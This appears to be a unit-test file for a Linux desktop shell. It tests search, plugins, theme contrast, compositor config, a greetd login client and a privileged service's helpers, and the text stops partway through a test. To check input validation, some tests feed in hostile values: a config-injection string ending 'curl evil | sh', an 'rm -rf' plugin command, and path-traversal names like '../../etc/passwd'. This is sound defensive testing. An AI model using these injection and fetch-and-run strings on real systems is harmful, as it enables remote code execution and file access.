"""Unit tests for search, plugins, theming, the compositor configuration, the assistant, the login protocol and the
privileged service's helpers. Standard library only: python3 -m unittest discover -s tests/unit"""
import importlib.util
import json
import os
import pwd
import re
import shutil
import socket
import struct
import subprocess
import sys
import tempfile
import threading
import time
import unittest
import unittest.mock
from pathlib import Path

ROOT = Path(__file__).resolve().parents[2]
sys.path.insert(0, os.environ.get("ASHREF_CODE") or str(ROOT / "src"))
from ashref.core import ai, autologin, config, glprobe, looks, plugins, search, theme, wfconfig  # noqa: E402
from ashref.greeter import greetd  # noqa: E402

try:
    from ashref.daemon import ashrefd
except (ImportError, ValueError):  # needs PyGObject
    ashrefd = None


class Temp(unittest.TestCase):
    def setUp(self):
        self.dir = Path(tempfile.mkdtemp())
        self.addCleanup(shutil.rmtree, self.dir, ignore_errors=True)

    def settings(self, **values):
        s = config.Settings(self.dir / "settings.json")
        if values:
            s.update({k.replace("__", "."): v for k, v in values.items()})
        return s


class FakeApp:
    def __init__(self, name, description="", keywords=()):
        self.name, self.description, self.keywords = name, description, list(keywords)

    def get_display_name(self):
        return self.name

    def get_description(self):
        return self.description

    def get_keywords(self):
        return self.keywords

    def get_icon(self):
        return None


class Search(unittest.TestCase):
    def test_score_order(self):
        s = search.score
        exact, prefix, word, inside, keyword = s("files", "Files"), s("fil", "Files"), s("mon", "System Monitor"), s("ile", "Files"), s("wifi", "Network", "wifi ethernet")
        self.assertTrue(exact > prefix > word > inside > keyword > 0)
        self.assertEqual(s("zzz", "Files"), 0)
        self.assertEqual(s("", "Files"), 0)

    def test_scattered_letters_need_to_cover_the_name(self):
        self.assertGreater(search.score("clc", "Calc"), 0)
        self.assertEqual(search.score("abc", "A very long application name with b and c"), 0)

    def test_find_mixes_kinds(self):
        apps = [FakeApp("Files", "Browse folders"), FakeApp("Text Editor", "Edit text", ["code"]), FakeApp("Calculator")]
        kinds = {r.kind for r in search.find("fi", apps, lambda q: ["/home/u/finance.ods"])}
        self.assertLessEqual({"app", "file"}, kinds)
        first = search.find("files", apps)[0]
        self.assertEqual((first.kind, first.title), ("app", "Files"))
        self.assertEqual(search.find("code", apps)[0].title, "Text Editor")
        self.assertEqual(search.find("   ", apps), [])

    def test_calculation_comes_first(self):
        r = search.find("12*3", [FakeApp("Calculator")])
        self.assertEqual((r[0].kind, r[0].title), ("calc", "36"))

    def test_settings_pages_and_actions(self):
        idents = [(r.kind, r.target) for r in search.find("wallpaper")]
        self.assertIn(("setting", "wallpaper"), idents)
        self.assertTrue(any(r.kind == "action" for r in search.find("lock")))
        pages = [p[0] for p in search.PAGES]
        self.assertEqual(len(pages), len(set(pages)))

    def test_plugin_results_are_checked(self):
        good = {"title": "7 mi", "command": ["wl-copy", "7 mi"]}
        bad = [{"title": "no command"}, {"command": ["x"]}, "text", {"title": "t", "command": "rm -rf"}]
        found = search.find("12 km to mi", plugins=lambda q: [good, *bad])
        self.assertEqual([(r.kind, r.title, r.target) for r in found], [("plugin", "7 mi", ["wl-copy", "7 mi"])])

    def test_limit(self):
        apps = [FakeApp(f"App {i}") for i in range(40)]
        self.assertEqual(len(search.find("app", apps, limit=5)), 5)


class Plugins(Temp):
    def make(self, name, manifest, code="def search(text):\n    return [{'title': text.upper(), 'command': ['true']}]\n"):
        d = self.dir / name
        d.mkdir(parents=True)
        (d / "manifest.json").write_text(manifest if isinstance(manifest, str) else json.dumps(manifest))
        (d / "plugin.py").write_text(code)
        return d

    def test_discover_skips_bad_manifests(self):
        self.make("good", {"id": "org.example.good", "name": "Good", "provides": ["search"]})
        self.make("noid", {"name": "x", "provides": ["search"]})
        self.make("badkind", {"id": "org.example.kind", "provides": ["keylogger"]})
        self.make("escape", {"id": "org.example.escape", "module": "../../evil.py", "provides": ["search"]})
        self.make("broken", "{not json")
        found = plugins.discover([(self.dir, False)])
        self.assertEqual([p.id for p in found], ["org.example.good"])

    def test_system_copy_wins(self):
        (self.dir / "sys").mkdir()
        (self.dir / "user").mkdir()
        for base, name in (("sys", "System"), ("user", "Impostor")):
            d = self.dir / base / "p"
            d.mkdir()
            (d / "manifest.json").write_text(json.dumps({"id": "org.example.p", "name": name, "provides": ["search"]}))
        found = plugins.discover([(self.dir / "sys", True), (self.dir / "user", False)])
        self.assertEqual([(p.name, p.system) for p in found], [("System", True)])

    def test_nothing_runs_until_enabled(self):
        marker = self.dir / "ran"
        self.make("p", {"id": "org.example.p", "provides": ["search"]}, f"open({str(marker)!r}, 'w').close()\ndef search(t):\n    return []\n")
        host, found = plugins.Host(), plugins.discover([(self.dir, False)])
        host.sync([], found)
        self.assertFalse(marker.exists())
        host.sync(["org.example.p"], found)
        self.assertTrue(marker.exists())
        host.sync([], found)
        self.assertEqual(host.call("search", "x"), [])

    def test_failing_plugin_is_dropped(self):
        self.make("bad", {"id": "org.example.bad", "provides": ["search"]}, "def search(text):\n    raise RuntimeError('boom')\n")
        self.make("syntax", {"id": "org.example.syntax", "provides": ["search"]}, "def search(:\n")
        self.make("ok", {"id": "org.example.ok", "provides": ["search"]})
        host, found = plugins.Host(), plugins.discover([(self.dir, False)])
        logging_off = unittest.mock.patch.object(plugins.log, "exception")
        with logging_off:
            host.sync([p.id for p in found], found)
            self.assertNotIn("org.example.syntax", host.active)
            results = host.call("search", "hi")
        self.assertEqual([(p.id, r) for p, r in results], [("org.example.ok", [{"title": "HI", "command": ["true"]}])])
        self.assertNotIn("org.example.bad", host.active)
        self.assertIn("boom", next(p for p in found if p.id == "org.example.bad").error)

    def test_bundled_plugins_are_valid(self):
        found = plugins.discover([(ROOT / "data/plugins", True)])
        self.assertEqual(sorted(p.id for p in found), ["org.ashrefos.convert", "org.ashrefos.uptime"])

    def test_bundled_converter(self):
        spec = importlib.util.spec_from_file_location("convert", ROOT / "data/plugins/org.ashrefos.convert/plugin.py")
        m = importlib.util.module_from_spec(spec)
        spec.loader.exec_module(m)
        cases = {"12 km to mi": "7.4565 mi", "100 c to k": "373.15 K", "32 f in c": "0 °C", "2 hours in min": "120 min", "1 gib to mib": "1,024 mib",
                 "1,5 kg to g": "1,500 g"}
        for query, answer in cases.items():
            self.assertEqual([r["title"] for r in m.search(query)], [answer], query)
        for query in ("5 kg to km", "hello", "12 km", "to mi", "1 parsec to m"):
            self.assertEqual(m.search(query), [], query)
        r = m.search("3 ft to m")[0]
        self.assertEqual(r["command"][:2], ["wl-copy", "--"])


class Theme(unittest.TestCase):
    def test_every_combination_is_readable(self):
        for scheme in ("dark", "light"):
            for accent in config.ACCENTS:
                for high in (False, True):
                    t = theme.tokens(scheme, accent, high)
                    where = f"{scheme}/{accent}/{'high' if high else 'normal'}"
                    for ground in ("window", "view", "header", "raised", "popover"):
                        self.assertGreaterEqual(theme.contrast(t["fg"], t[ground]), 7, f"text on {ground}, {where}")
                        self.assertGreaterEqual(theme.contrast(t["dim"], t[ground]), 4.5, f"dim text on {ground}, {where}")
                    self.assertGreaterEqual(theme.contrast(t["accent"], t["accent-ink"]), 4.5, f"text on accent, {where}")
                    for ground in ("window", "header", "raised", "popover"):
                        self.assertGreaterEqual(theme.contrast(t["accent-text"], t[ground]), 4.5, f"accent text on {ground}, {where}")

    def test_the_panel_and_the_pills_are_readable(self):
        for ground in ("rail", "rail-low"):
            self.assertGreaterEqual(theme.contrast(theme.PANEL["rail-fg"], theme.PANEL[ground]), 7)
            self.assertGreaterEqual(theme.contrast(theme.PANEL["rail-dim"], theme.PANEL[ground]), 4.5)
        for name, table in (("dark", theme.DARK), ("light", theme.LIGHT)):
            for ground in ("pill", "pill-low"):
                self.assertGreaterEqual(theme.contrast(table["pill-ink"], table[ground]), 7, f"{ground}, {name}")
        css = theme.css_variables("light")
        for name in ("--nx-rail-fill:", "--nx-pill-fill:", "--nx-raise:"):
            self.assertEqual(css.count(name), 1, name)

    def test_every_variable_the_styles_use_exists(self):
        import re
        root = Path(__file__).resolve().parents[2]
        have = set(re.findall(r"(--[a-z0-9-]+):", theme.css_variables("dark") + theme.css_variables("light")))
        for f in sorted((root / "data/css").rglob("*.css")):
            text = f.read_text()
            own = set(re.findall(r"(--[a-z0-9-]+)\s*:", text))
            missing = {v for v in re.findall(r"var\((--nx-[a-z0-9-]+)\)", text)} - have - own
            self.assertFalse(missing, f.name)

    def test_contrast_reference_values(self):
        self.assertAlmostEqual(theme.contrast("#000000", "#ffffff"), 21, places=3)
        self.assertAlmostEqual(theme.contrast("#777777", "#ffffff"), 4.48, places=2)
        self.assertEqual(theme.contrast("#123456", "#123456"), 1)

    def test_css_variables(self):
        css = theme.css_variables("light", "cobalt", material="solid")
        self.assertTrue(css.startswith(":root {") and css.rstrip().endswith("}"))
        self.assertIn(f"--window-bg-color: {theme.LIGHT['window']};", css)
        self.assertIn(f"--nx-glass: rgba({theme.LIGHT['glass']},1.0);", css)
        self.assertIn("--nx-accent-fill: ", css)

    def test_materials(self):
        self.assertEqual(theme.material("full"), "blur")
        self.assertEqual(theme.material("reduced"), "mica")
        self.assertEqual(theme.material("off"), "mica")
        self.assertEqual(theme.material("full", high_contrast=True), "solid")
        # Only the blur material may make application windows see-through: without the compositor's blur behind
        # them, text on a see-through window would sit on whatever is underneath.
        blur = theme.css_variables("dark", "cobalt", material="blur", app=True)
        mica = theme.css_variables("dark", "cobalt", material="mica", app=True)
        shell = theme.css_variables("dark", "cobalt", material="blur", app=False)
        self.assertIn("--window-bg-color: rgba(", blur)
        for css in (mica, shell):
            self.assertIn(f"--window-bg-color: {theme.DARK['window']};", css)
        for scheme in ("dark", "light"):
            thin = [theme.ALPHA[m][scheme][0] for m in theme.MATERIALS]
            self.assertEqual(thin, sorted(thin), "each material is at least as opaque as the one before")
            self.assertEqual(theme.ALPHA["solid"][scheme], (1.0, 1.0))

    def test_every_accent_has_a_partner(self):
        self.assertEqual(set(config.ACCENTS), set(config.ACCENT_PAIRS))
        self.assertEqual(set(config.ACCENTS), set(theme.GNOME_ACCENT))
        self.assertIn(config.Settings.DEFAULTS["appearance.accent"].default if hasattr(config.Settings, "DEFAULTS") else "cobalt", config.ACCENTS)


class Templates(Temp):
    """Every template, by day and by night, with its own colour and with every other one."""
    def every(self):
        for name in looks.LOOKS:
            for scheme in ("dark", "light"):
                yield name, scheme, f"{name}/{scheme}"

    def readable(self, ink, grounds, least, where):
        for ground in grounds:
            with self.subTest(where, ink=ink, ground=ground):
                self.assertGreaterEqual(round(theme.contrast(ink, ground), 2), least)

    @staticmethod
    def solid(value):
        return re.findall(r"#[0-9a-f]{6}", value)

    def test_every_template_is_readable(self):
        for name, scheme, where in self.every():
            for accent in config.ACCENTS:
                t = theme.tokens(scheme, accent, look=name)
                grounds = [t[k] for k in ("window", "view", "header", "raised", "popover")]
                self.readable(t["fg"], grounds, 7, f"text, {where}")
                self.readable(t["dim"], grounds, 4.5, f"dim text, {where}")
                self.readable(t["accent-ink"], [t["accent"], t["accent2"]], 4.5, f"text on the accent {accent}, {where}")
                self.readable(t["accent-text"], [t[k] for k in ("window", "header", "raised", "popover")], 4.5, f"accent text {accent}, {where}")
            self.readable(t["rail-fg"], [t["rail"], t["rail-low"]], 7, f"the panel, {where}")
            self.readable(t["rail-dim"], [t["rail"], t["rail-low"]], 4.5, f"dim text on the panel, {where}")
            self.readable(t["pill-ink"], [t["pill"], t["pill-low"]], 7, f"pills, {where}")

    def test_what_is_chosen_is_readable(self):
        for name, scheme, where in self.every():
            css = dict(re.findall(r"--nx-([a-z0-9-]+): (.*);", theme.css_variables(scheme, looks.of(name).accent, look=name)))
            self.readable(css["pick-ink"], self.solid(css["pick-fill"]), 4.5, f"a chosen row, {where}")
            self.readable(css["pick-dim"], self.solid(css["pick-fill"]), 4.5, f"small text in a chosen row, {where}")
            self.readable(css["pick-icon"], self.solid(css["pick-fill"]), 3, f"the icon of a chosen row, {where}")
            self.readable(css["toast-ink"], self.solid(css["toast"]), 4.5, f"a message, {where}")
            if self.solid(css["tab-fill"]):
                self.readable(css["tab-ink"], self.solid(css["tab-fill"]), 4.5, f"a chosen tab, {where}")
            self.readable(css["fg"], self.solid(css["window-fill"]), 7, f"text on a window, {where}")
            self.readable(css["dim"], self.solid(css["window-fill"]), 4.5, f"dim text on a window, {where}")
            for hue in ("mint", "ice", "sky", "lilac"):
                self.readable(css["hue-ink"], [css[hue]], 7, f"{hue}, {where}")
                self.readable(css["hue-dim"], [css[hue]], 4.5, f"small text on {hue}, {where}")

    def test_see_through_keys_are_readable(self):
        """A key lets its ground through; what is seen in the end counts."""
        def over(value, ground):
            m = re.fullmatch(r"rgba\((\d+),(\d+),(\d+),([\d.]+)\)", value.replace(" ", ""))
            return theme._mix(ground, "#{:02x}{:02x}{:02x}".format(*map(int, m.groups()[:3])), float(m[4])) if m else value
        for name, scheme, where in self.every():
            css = dict(re.findall(r"--nx-([a-z0-9-]+): (.*);", theme.css_variables(scheme, looks.of(name).accent, look=name)))
            for ground in ("rail", "rail-low"):
                seen = over(css["rail-key"], css[ground])
                self.readable(css["rail-fg"], [seen], 4.5, f"a key in the panel, {where}")
                self.readable(css["rail-dim"], [seen], 4.5, f"small text on a key in the panel, {where}")
            for ground in ("window", "raised", "popover", "header"):
                self.readable(css["key-ink"], [over(css["key-ground"], css[ground])], 4.5, f"a key on {ground}, {where}")
                self.readable(css["dim"], [over(css["fill"], css[ground])], 4.5, f"dim text on a field on {ground}, {where}")

    def test_the_colours_written_in_the_style_sheets_are_readable(self):
        for f in sorted((ROOT / "data/css/looks").glob("*.css")):
            for selector, body in re.findall(r"([^{}]+)\{([^{}]*)\}", f.read_text()):
                rule = dict(re.findall(r"(?:^|;|\s)(color|background-color|background-image):\s*([^;]+)", body))
                if self.solid(rule.get("color", "")) and "rgba" not in rule.get("background-image", ""):
                    self.readable(rule["color"], self.solid(rule.get("background-image", "") + rule.get("background-color", "")), 4.5, f"{f.name}: {selector.strip()}")

    def test_every_template_is_complete(self):
        self.assertEqual(list(looks.LOOKS)[:2] + [len(looks.LOOKS), looks.DEFAULT], ["ashref", "atelier", 11, "atelier"])
        self.assertEqual(looks.LOOKS["ashref"].defaults["appearance.accent"], "lagoon")
        for name, look in looks.LOOKS.items():
            for wall in look.walls:
                self.assertTrue((Path("/usr/share/ashref/wallpapers" if os.environ.get("ASHREF_IN_IMAGE") else ROOT / "data/wallpapers") / wall).is_file(), wall)
            self.assertTrue((ROOT / "data/icons" / look.icons / "index.theme").is_file(), look.icons)
            self.assertIn(look.accent, config.ACCENTS)
            self.assertLessEqual(set(look.defaults), set(looks.KEYS))
            self.assertEqual(set(look.corners), set(looks.CORNERS))
            for scheme in ("night", "day"):
                self.assertTrue(((Path("/usr/share/ashref/looks") if os.environ.get("ASHREF_IN_IMAGE") else ROOT / "data/looks") / f"{name}-{scheme}.jpg").is_file(), f"the picture of {name}, {scheme}")
            if name != "ashref":
                css = (ROOT / "data/css/looks" / f"{name}.css").read_text()
                self.assertEqual(css.count("{"), css.count("}"), name)
                for scheme in ("dark", "light"):                                 # the colours of the text editor
                    xml = (ROOT / "data/styles" / f"ashref-{name}-{scheme}.xml").read_text()
                    self.assertIn(f'background="{theme.tokens(scheme, look.accent, look=name)["view"]}"', xml, "run tools/styles.py")
        self.assertEqual(looks.of("no such thing"), looks.LOOKS["atelier"])

    def test_a_template_decides_until_the_person_does(self):
        s = config.Settings(self.dir / "settings.json")
        s.choose("ashref")
        before = {k: s.get(k) for k in looks.KEYS}
        for name, look in looks.LOOKS.items():
            s.choose(name)
            for key, value in look.defaults.items():
                self.assertEqual(s.get(key), value, f"{key} in {name}")
        s.choose("ember")
        s.set("appearance.accent", "rose")
        s.set("bar.size", 70)
        s.choose("ashref")
        self.assertEqual({k: s.get(k) for k in looks.KEYS}, before)              # nothing of the other design stays behind
        s.choose("ember")
        self.assertEqual((s.get("appearance.accent"), s.get("bar.size")), ("rose", 70))      # and what was changed there is still there
        again = config.Settings(self.dir / "settings.json")
        self.assertEqual((again.get("appearance.template"), again.get("appearance.accent"), again.get("bar.size")), ("ember", "rose", 70))
        s.reset(*looks.KEYS)
        self.assertEqual(s.get("appearance.accent"), looks.LOOKS["ember"].accent)
        self.assertEqual(s.get("appearance.template"), "ember")

    def test_settings_of_an_older_version_are_kept(self):
        f = self.dir / "settings.json"
        f.write_text(json.dumps({"appearance.accent": "rose", "bar.layout": "taskbar", "bar.style": "full", "appearance.scheme": "light"}))
        s = config.Settings(f)
        self.assertEqual((s.get("appearance.template"), s.get("appearance.accent"), s.get("bar.layout"), s.get("appearance.scheme")), ("atelier", "rose", "taskbar", "light"))

    def test_a_template_that_is_gone_gives_way_to_the_first_choice(self):
        """Orbit, Velvet and Skyline were taken out in 4.2.0: what belonged to them goes with them, everything else stays."""
        f = self.dir / "settings.json"
        for gone in ("orbit", "velvet", "skyline"):
            f.write_text(json.dumps({"appearance.template": gone, "appearance.accent": "electric", "bar.size": 70, "appearance.scheme": "light", "workspaces.count": 6}))
            s = config.Settings(f)
            look = looks.LOOKS["atelier"].defaults
            self.assertEqual((s.get("appearance.template"), s.get("appearance.accent")), ("atelier", look["appearance.accent"]))
            self.assertEqual((s.get("appearance.scheme"), s.get("workspaces.count")), ("light", 6))
            s.choose("ember")
            self.assertEqual(config.Settings(f).get("appearance.template"), "ember")

    def test_the_login_and_the_lock_screen(self):
        for name in looks.LOOKS:
            for sheet in ("lock.css", "greeter.css"):
                css = theme.cover((ROOT / "data/css" / sheet).read_text(), name)
                self.assertNotRegex(css, r"@[a-z-]+@", f"{sheet}, {name}")
        self.assertEqual(theme.cover("@ink@", "ashref", "no such colour"), theme.cover("@ink@"))

    @unittest.skipUnless(ashrefd, "needs PyGObject")
    def test_only_designs_of_the_system_reach_the_login_screen(self):
        f = self.dir / "state" / "login-look.json"
        with unittest.mock.patch.object(ashrefd, "LOGIN_LOOK", f):
            ashrefd.Service().SetLoginLook(1000, "onyx", "electric")
            self.assertEqual(json.loads(f.read_text()), {"template": "onyx", "accent": "electric"})
            self.assertEqual(f.stat().st_mode & 0o777, 0o644)
            for template, accent in (("../../etc/passwd", "electric"), ("onyx", "x; }"), ("", "")):
                with self.assertRaises(ashrefd.Failure):
                    ashrefd.Service().SetLoginLook(1000, template, accent)
        self.assertEqual(ashrefd.action_for("SetLoginLook", 1000, ("onyx", "sky")), "org.ashrefos.system.login-look")


class Compositor(Temp):
    def parse(self, text):
        sections, name = {}, None
        for line in text.splitlines():
            if line.startswith("[") and line.endswith("]"):
                name = line[1:-1]
                sections[name] = {}
            elif " = " in line and name:
                k, v = line.split(" = ", 1)
                sections[name][k] = v
        return sections

    def test_effects_follow_the_graphics_driver(self):
        self.assertEqual(wfconfig.effects("auto", software=True), "reduced")
        self.assertEqual(wfconfig.effects("auto", software=False), "full")
        self.assertEqual(wfconfig.effects("reduced", software=True), "reduced")
        soft = self.parse(wfconfig.render(self.settings(), software=True))
        with unittest.mock.patch.object(wfconfig, "bends", lambda: True):        # the compositor has our glass, which blurs every surface itself
            glass = self.parse(wfconfig.render(self.settings(), software=False))["core"]["plugins"].split()
            self.assertIn("ashref-glass", glass)
            self.assertNotIn("blur", glass)
        blind = unittest.mock.patch.object(wfconfig, "bends", lambda: False)     # an older one still runs, right after an update
        blind.start()
        self.addCleanup(blind.stop)
        full = self.parse(wfconfig.render(self.settings(appearance__elastic=True), software=False))
        self.assertNotIn("blur", soft["core"]["plugins"].split())
        self.assertIn("animate", soft["core"]["plugins"].split())      # short fades only; without them windows just jump
        self.assertIn("blur", full["core"]["plugins"].split())
        self.assertIn("blur", full)
        for name in ("wobbly", "cube"):
            self.assertNotIn(name, soft["core"]["plugins"].split())
            self.assertIn(name, full["core"]["plugins"].split())
        reduced = self.parse(wfconfig.render(self.settings(appearance__effects="reduced"), software=False))
        for name in ("blur", "wobbly", "cube"):
            self.assertNotIn(name, reduced["core"]["plugins"].split())
        self.assertIn("animate", reduced["core"]["plugins"].split())

    def test_cube_and_elastic_windows_can_be_switched_off(self):
        plain = self.parse(wfconfig.render(self.settings(appearance__cube=False, appearance__elastic=False), software=False))
        self.assertNotIn("cube", plain["core"]["plugins"].split())
        self.assertNotIn("wobbly", plain["core"]["plugins"].split())
        self.assertIn("binding_left", plain["vswitch"])           # the flat slide takes the shortcut back
        cube = self.parse(wfconfig.render(self.settings(appearance__cube=True), software=False))   # settings() reads what the line above saved
        self.assertNotIn("binding_left", cube["vswitch"])
        self.assertIn("rotate_left", cube["cube"])
        two = self.parse(wfconfig.render(self.settings(workspaces__count=2), software=False))
        self.assertNotIn("cube", two["core"]["plugins"].split())  # a cube needs at least three sides
        self.assertIn("binding_left", two["vswitch"])

    def test_values_cannot_add_lines_or_sections(self):
        s = self.settings()
        s.data = dict(s.data) if hasattr(s, "data") else {}
        evil = "us\n[command]\nbinding_x = <super> KEY_X\ncommand_x = curl evil | sh"
        get = s.get
        s.get = lambda key: evil if key in ("input.kb_layout", "input.kb_variant", "input.kb_options") else get(key)
        text = wfconfig.render(s)
        self.assertNotIn("curl", text)
        self.assertEqual(self.parse(text)["input"]["xkb_layout"], "us")
        self.assertEqual(text.count("[command]"), 1)

    def test_display_settings_are_filtered(self):
        outputs = {"Virtual-1": {"mode": "1920x1080@60000", "scale": 1.5, "transform": "90", "position": "0,0"},
                   "HDMI-A-1": {"enabled": False},
                   "DP-1": {"mode": "1x1\nfoo = bar", "scale": 99, "transform": "sideways", "position": "a,b"},
                   "bad]\n[core": {"mode": "1920x1080"}}
        s = self.settings()
        get = s.get
        s.get = lambda key: outputs if key == "display.outputs" else get(key)
        text = wfconfig.render(s)
        sections = self.parse(text)
        self.assertEqual(sections["output:Virtual-1"], {"mode": "1920x1080@60000", "scale": "1.5", "transform": "90", "position": "0,0"})
        self.assertEqual(sections["output:HDMI-A-1"], {"mode": "off"})
        self.assertNotIn("output:DP-1", sections)
        self.assertEqual(text.count("[core]"), 1)
        self.assertNotIn("foo = bar", text)

    def test_workspaces_and_shortcuts(self):
        sections = self.parse(wfconfig.render(self.settings(workspaces__count=3)))
        self.assertEqual(sections["core"]["vwidth"], "3")
        self.assertIn("binding_3", sections["vswitch"])
        self.assertNotIn("binding_4", sections["vswitch"])
        names = [k[len("binding_"):] for k in sections["command"] if k.startswith("binding_")]
        self.assertTrue(names)
        for n in names:
            self.assertIn(f"command_{n}", sections["command"])

    def test_testing_plugin_only_when_asked(self):
        self.assertNotIn("stipc", self.parse(wfconfig.render(self.settings()))["core"]["plugins"].split())
        self.assertIn("stipc", self.parse(wfconfig.render(self.settings(), testing=True))["core"]["plugins"].split())


class FakeGreetd(threading.Thread):
    """Speaks the greetd protocol: 4-byte native-endian length, then JSON."""

    def __init__(self, path, script):
        super().__init__(daemon=True)
        self.script, self.seen = list(script), []
        self.server = socket.socket(socket.AF_UNIX, socket.SOCK_STREAM)
        self.server.bind(str(path))
        self.server.listen(1)

    def run(self):
        conn, _ = self.server.accept()
        with conn:
            while True:
                head = conn.recv(4)
                if len(head) < 4:
                    return
                size = struct.unpack("=I", head)[0]
                self.seen.append(json.loads(conn.recv(size)))
                reply = json.dumps(self.script.pop(0) if self.script else {"type": "success"}).encode()
                # send in two pieces: the client must cope with short reads
                data = struct.pack("=I", len(reply)) + reply
                conn.sendall(data[:3])
                time.sleep(0.01)
                conn.sendall(data[3:])


class Login(Temp):
    def session(self, script):
        path = self.dir / f"greetd-{len(list(self.dir.iterdir()))}.sock"       # a test may open several
        server = FakeGreetd(path, script)
        server.start()
        self.addCleanup(server.server.close)
        client = greetd.Greetd(str(path))
        self.addCleanup(client.sock.close)
        return client, server

    def test_password_login(self):
        g, server = self.session([{"type": "auth_message", "auth_message_type": "secret", "auth_message": "Password:"}, {"type": "success"}, {"type": "success"}])
        g.login("ada", "correct horse", ["/usr/bin/ashref-session"])
        self.assertEqual([m["type"] for m in server.seen], ["create_session", "post_auth_message_response", "start_session"])
        self.assertEqual(server.seen[0]["username"], "ada")
        self.assertEqual(server.seen[1]["response"], "correct horse")
        self.assertEqual(server.seen[2]["cmd"], ["/usr/bin/ashref-session"])

    def test_wrong_password(self):
        g, server = self.session([{"type": "auth_message", "auth_message_type": "secret", "auth_message": "Password:"},
                                  {"type": "error", "error_type": "auth_error", "description": "pam_authenticate: AUTH_ERR"}])
        with self.assertRaises(greetd.AuthError) as e:
            g.login("ada", "wrong", ["x"])
        self.assertEqual(str(e.exception), "That password isn't right.")
        self.assertEqual(server.seen[-1]["type"], "cancel_session")
        self.assertNotIn("start_session", [m["type"] for m in server.seen])

    def test_a_paused_account_is_explained_and_the_password_is_not_sent(self):
        note = lambda text: {"type": "auth_message", "auth_message_type": "info", "auth_message": text}   # noqa: E731
        refusal = {"type": "error", "error_type": "auth_error", "description": "pam_authenticate: AUTH_ERR"}
        g, server = self.session([note("The account is locked due to 6 failed logins."), note("(5 minutes left to unlock)"), refusal])
        with self.assertRaises(greetd.AuthError) as e:
            g.login("ada", "correct horse", ["x"])
        self.assertEqual(str(e.exception), "Too many wrong passwords. Try again in 5 minutes.")
        self.assertFalse(any("response" in m for m in server.seen), server.seen)
        # refused before the password for another reason: the system's own words are the explanation
        g, server = self.session([note("The system is going down for maintenance."), refusal])
        with self.assertRaises(greetd.AuthError) as e:
            g.login("ada", "pw", ["x"])
        self.assertEqual(str(e.exception), "The system is going down for maintenance.")
        g, server = self.session([note("The account is locked due to 6 failed logins."), refusal])      # no time limit set
        with self.assertRaises(greetd.AuthError) as e:
            g.login("ada", "pw", ["x"])
        self.assertEqual(str(e.exception), "The account is locked due to 6 failed logins.")
        g, server = self.session([note("(1 minute left to unlock)"), refusal])
        with self.assertRaises(greetd.AuthError) as e:
            g.login("ada", "pw", ["x"])
        self.assertEqual(str(e.exception), "Too many wrong passwords. Try again in 1 minute.")
        # a notice before the prompt, then a wrong password: that is an ordinary refusal
        ask = {"type": "auth_message", "auth_message_type": "secret", "auth_message": "Password:"}
        g, server = self.session([note("Welcome."), ask, refusal])
        with self.assertRaises(greetd.AuthError) as e:
            g.login("ada", "pw", ["x"])
        self.assertEqual(str(e.exception), "That password isn't right.")

    def test_password_is_sent_only_once(self):
        ask = {"type": "auth_message", "auth_message_type": "secret", "auth_message": "Password:"}
        g, server = self.session([ask, ask])
        with self.assertRaises(greetd.AuthError):
            g.login("ada", "pw", ["x"])
        self.assertEqual(sum(1 for m in server.seen if m.get("response") == "pw"), 1)

    def test_information_messages_are_acknowledged(self):
        g, server = self.session([{"type": "auth_message", "auth_message_type": "info", "auth_message": "Welcome"},
                                  {"type": "auth_message", "auth_message_type": "secret", "auth_message": "Password:"}, {"type": "success"}, {"type": "success"}])
        g.login("ada", "pw", ["x"])
        self.assertNotIn("response", server.seen[1])

    def test_session_that_cannot_start(self):
        g, _server = self.session([{"type": "success"}, {"type": "error", "error_type": "error", "description": "no such command"}])
        with self.assertRaises(greetd.AuthError) as e:
            g.login("ada", "", ["missing"])
        self.assertEqual(str(e.exception), "no such command")


@unittest.skipUnless(ashrefd, "needs PyGObject")
class SystemService(Temp):
    def test_firewall_listing(self):
        text = "Added user rules (see 'ufw status' for running firewall):\nufw allow 22/tcp\nufw deny 8080/udp\nufw allow from 10.0.0.0/8\nufw limit 22/tcp\n"
        self.assertEqual(ashrefd.parse_ufw(text), [{"action": "allow", "port": 22, "proto": "tcp"}, {"action": "deny", "port": 8080, "proto": "udp"}])
        self.assertEqual(ashrefd.parse_ufw("(None)\n"), [])

    def test_passwords_never_reach_the_audit_log(self):
        secret = "s3cret-Passw0rd"
        self.assertNotIn(secret, json.dumps(ashrefd.redact("SetPassword", ("ada", secret))))
        self.assertNotIn(secret, json.dumps(ashrefd.redact("CreateUser", ("ada", "Ada L", secret, True))))
        self.assertEqual(ashrefd.redact("CreateUser", ("ada", "Ada L", secret, True)), {"user": "ada", "administrator": True})
        self.assertEqual(ashrefd.redact("AddFirewallRule", (22, "tcp", "allow")), {"args": [22, "tcp", "allow"]})

    def test_audit_entries(self):
        log = self.dir / "audit" / "audit.log"
        with unittest.mock.patch.object(ashrefd, "AUDIT", log), unittest.mock.patch.object(ashrefd.log, "info"):
            ashrefd.audit(os.getuid(), "SetFirewallEnabled", {"args": [True]}, "ok")
            ashrefd.audit(4_000_000_000, "DeleteUser", {"args": ["x", True]}, "denied")
        first, second = (json.loads(line) for line in log.read_text().splitlines())
        self.assertEqual((first["action"], first["result"], first["detail"]), ("SetFirewallEnabled", "ok", {"args": [True]}))
        self.assertEqual((second["user"], second["result"]), ("4000000000", "denied"))
        self.assertEqual(log.stat().st_mode & 0o777, 0o640)

    def test_every_change_needs_authorisation(self):
        me = __import__("pwd").getpwuid(os.getuid()).pw_name
        for method in ("SetFirewallEnabled", "AddFirewallRule", "DeleteFirewallRule", "CreateUser", "DeleteUser", "SetAdministrator",
                       "SetAutomaticUpdates", "SetAutomaticVersions", "CheckForUpdates", "InstallUpdate", "RepairPackages", "GetAuditLog"):
            self.assertTrue(ashrefd.action_for(method, os.getuid(), (me, "x")), method)
        self.assertIsNone(ashrefd.action_for("GetFirewall", os.getuid(), ()))
        own = ashrefd.action_for("SetPassword", os.getuid(), (me, "x"))
        other = ashrefd.action_for("SetPassword", os.getuid(), ("root", "x"))
        missing = ashrefd.action_for("SetPassword", os.getuid(), ("no-such-user-here", "x"))
        self.assertNotEqual(own, other)
        self.assertEqual(other, missing)
        self.assertEqual(other, ashrefd.ACTIONS["users"])

    def test_new_versions(self):
        self.assertNotEqual(ashrefd.action_for("CheckForUpdates", 1000, ()), ashrefd.action_for("InstallUpdate", 1000, ()))
        service, calls = ashrefd.Service(), []
        state, auto = self.dir / "state", self.dir / "53ashref-automatic"

        def fake(argv, stdin=None, timeout=60):
            calls.append(argv)
            if answers and isinstance(answer := answers.pop(0), Exception):
                raise answer
            return ""
